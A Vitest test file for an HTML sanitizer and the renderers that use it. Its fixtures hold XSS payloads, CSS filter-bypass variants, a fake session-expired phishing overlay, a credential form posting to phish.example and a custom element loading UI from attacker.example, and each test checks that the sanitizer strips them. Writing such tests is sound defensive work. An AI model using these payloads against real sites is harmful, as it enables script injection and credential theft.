// @vitest-environment jsdom
import { describe, expect, it } from 'vitest'
import { render } from 'lit'
import { sanitizeHtml } from './safeHtml'
import { possiblyHtml } from './interpolation'
import { renderText } from './renderers/textRenderer'
import { renderHtmlCell } from './renderers/columnRenderers/htmlColumnRenderer'
import { TextContainer } from '@mateu/shared/apiClients/dtos/componentmetadata/TextContainer'

const XSS = '<img src=x onerror="globalThis.__pwnedHtml=1"><script>globalThis.__pwnedHtml=1</script>'

describe('sanitizeHtml (HTML sinks fed with data: header texts, texts, html cells/fields)', () => {
    it('strips event handlers and scripts but keeps simple markup', () => {
        const out = sanitizeHtml('<b>Bold</b> ' + XSS + ' <a href="javascript:alert(1)">x</a>')
        expect(out).toContain('<b>Bold</b>')
        expect(out).toContain('<img src="x">')
        expect(out).not.toMatch(/onerror|<script|javascript:/i)
    })

    it('what only looks like a tag is read as it was written', () => {
        const text = (html: string) => new DOMParser().parseFromString(sanitizeHtml(html), 'text/html').body.textContent
        expect(text('a List<String> b')).toBe('a List<String> b')
        expect(text('Map<K, V> and <b2> by <jane@mirador.test>')).toBe('Map<K, V> and <b2> by <jane@mirador.test>')
        expect(text('1 < 2 <b>bold</b><br>')).toBe('1 < 2 bold')
        expect(sanitizeHtml('<B>x</B><vaadin-icon icon="vaadin:x"></vaadin-icon>')).toBe('<b>x</b><vaadin-icon icon="vaadin:x"></vaadin-icon>')
        expect(sanitizeHtml('<svg><linearGradient id="g"></linearGradient></svg>')).toContain('linearGradient')
        // turning something into text opens nothing: what is left is sanitized as before
        expect(sanitizeHtml('<scr<x>ipt>alert(1)</scr</x>ipt><y><img src=x onerror=alert(1)>')).not.toMatch(/<script|onerror/i)
    })

    it('W-5: a value cannot paint a page-covering overlay — no <style>, no fixed/absolute position, no z-index', () => {
        const out = sanitizeHtml('<style>body{display:none}</style>'
            + '<div style="position:fixed;inset:0;background:#fff;z-index:9999;color:red">Session expired — '
            + '<a href="https://evil.example">sign in again</a></div>'
            + '<span style="POSITION : Absolute ; top:0">x</span><b style="font-weight:bold">ok</b>')
        expect(out).not.toMatch(/<style|display:none/i)
        expect(out).not.toMatch(/position\s*:\s*(fixed|absolute|sticky)/i)
        expect(out).not.toMatch(/z-index/i)
        expect(out).toContain('background:#fff')
        expect(out).toContain('color:red')
        expect(out).toContain('font-weight:bold')
        expect(out).toContain('Session expired')
    })

    it('N-9: the overlay filter reads the style as the browser does — comments, escapes and var() do not get through', () => {
        for (const style of [
            'position/**/:fixed;inset:0;z-index/**/:9999;background:#fff',
            '/**/position:fixed;inset:0',
            '/*;*/position:fixed',
            'p\\6fsition:fixed;inset:0',
            'position:f\\69xed',
            'position:var(--x,fixed)',
            'z\\-index:5',
            'POSITION : Absolute !important',
        ]) {
            const out = sanitizeHtml(`<div style="${style}">x</div>`)
            const div = new DOMParser().parseFromString(out, 'text/html').querySelector('div')!
            const kept = div.getAttribute('style') ?? ''
            expect(kept, style).not.toMatch(/position|z-?\\?-?index|6f|69/i)
        }
        // what lifts nothing stays as written
        expect(sanitizeHtml('<div style="position:relative;color:red">x</div>')).toContain('position:relative;color:red')
    })

    it('keeps an allow-listed custom element (vaadin-icon) but drops its on… attributes', () => {
        const out = sanitizeHtml('<vaadin-icon icon="vaadin:check" onclick="x()"></vaadin-icon>')
        expect(out).toContain('<vaadin-icon icon="vaadin:check">')
        expect(out).not.toContain('onclick')
    })

    it('drops a <mateu-ux> pointing at another origin (B1: credentials + remote UI injection)', () => {
        const out = sanitizeHtml('Mug <mateu-ux baseurl="https://attacker.example" route="pwned" '
            + 'consumedroute="y" id="z"></mateu-ux><mateu-ui baseurl="https://attacker.example"></mateu-ui>')
        expect(out).not.toMatch(/mateu-ux|mateu-ui|attacker/i)
        expect(out).toContain('Mug')
    })

    it('drops every custom element that is not allow-listed, and unknown attributes of an allowed one', () => {
        const out = sanitizeHtml('<x-widget src="//evil"></x-widget><mateu-drawer opened></mateu-drawer>'
            + '<vaadin-grid items="x"></vaadin-grid><vaadin-icon icon="vaadin:user" src="//evil/i.svg"></vaadin-icon>'
            + '<div is="mateu-ux"></div>')
        // (DOMPurify empties a customised built-in's `is` instead of removing it: inert)
        expect(out).not.toMatch(/x-widget|mateu-drawer|vaadin-grid|evil|mateu-ux/)
        expect(out).toContain('<vaadin-icon icon="vaadin:user">')
    })

    it('drops form controls (no credential-harvesting form from a value)', () => {
        const out = sanitizeHtml('<form action="https://phish.example"><input type="password" name="p">'
            + '<button formaction="https://phish.example">Go</button><select><option>a</option></select>'
            + '<textarea>t</textarea></form><b>kept</b>')
        expect(out).not.toMatch(/<form|<input|<button|<select|<option|<textarea|formaction|phish/i)
        expect(out).toContain('<b>kept</b>')
    })

    it('a header title keeps its own markup and shows interpolated data as text (M-S4)', () => {
        const title = possiblyHtml('<b>${state.name}</b>', { name: XSS + '<form action="https://phish"><input type=password></form>' }, {})!
        const out = sanitizeHtml(title)
        expect(out.startsWith('<b>')).toBe(true)
        expect(out).not.toMatch(/<img|<script|<form|<input/i)
        expect(out).toContain('&lt;img src=x')
    })
})

describe('rendered HTML sinks', () => {
    it('textRenderer (div container) renders state markup sanitized: no handler, no form, no mateu-ux', () => {
        const host = document.createElement('div')
        const component: any = {
            type: 'ClientSide', id: 't1', metadata: { type: 'Text', container: TextContainer.div,
                text: '<b>Hi</b> ${state.name}' }
        }
        render(renderText(component, { name: XSS + '<form><input type=password></form><mateu-ux baseurl="https://x"></mateu-ux><i>ok</i>' }, {}, {}, {}), host)
        const div = host.querySelector('div')!
        expect(div.querySelector('b')?.textContent).toBe('Hi')
        expect(div.querySelector('i')?.textContent).toBe('ok')
        expect(div.querySelector('img')!.hasAttribute('onerror')).toBe(false)
        expect(div.querySelector('script, form, input, mateu-ux')).toBeNull()
    })

    it('htmlColumnRenderer sanitizes the cell value', () => {
        const host = document.createElement('div')
        render(renderHtmlCell({ c: '<i>ok</i>' + XSS }, {} as any, { path: 'c' } as any, '', ''), host)
        expect(host.querySelector('i')?.textContent).toBe('ok')
        expect(host.querySelector('img')!.hasAttribute('onerror')).toBe(false)
        expect(host.querySelector('script')).toBeNull()
    })
})
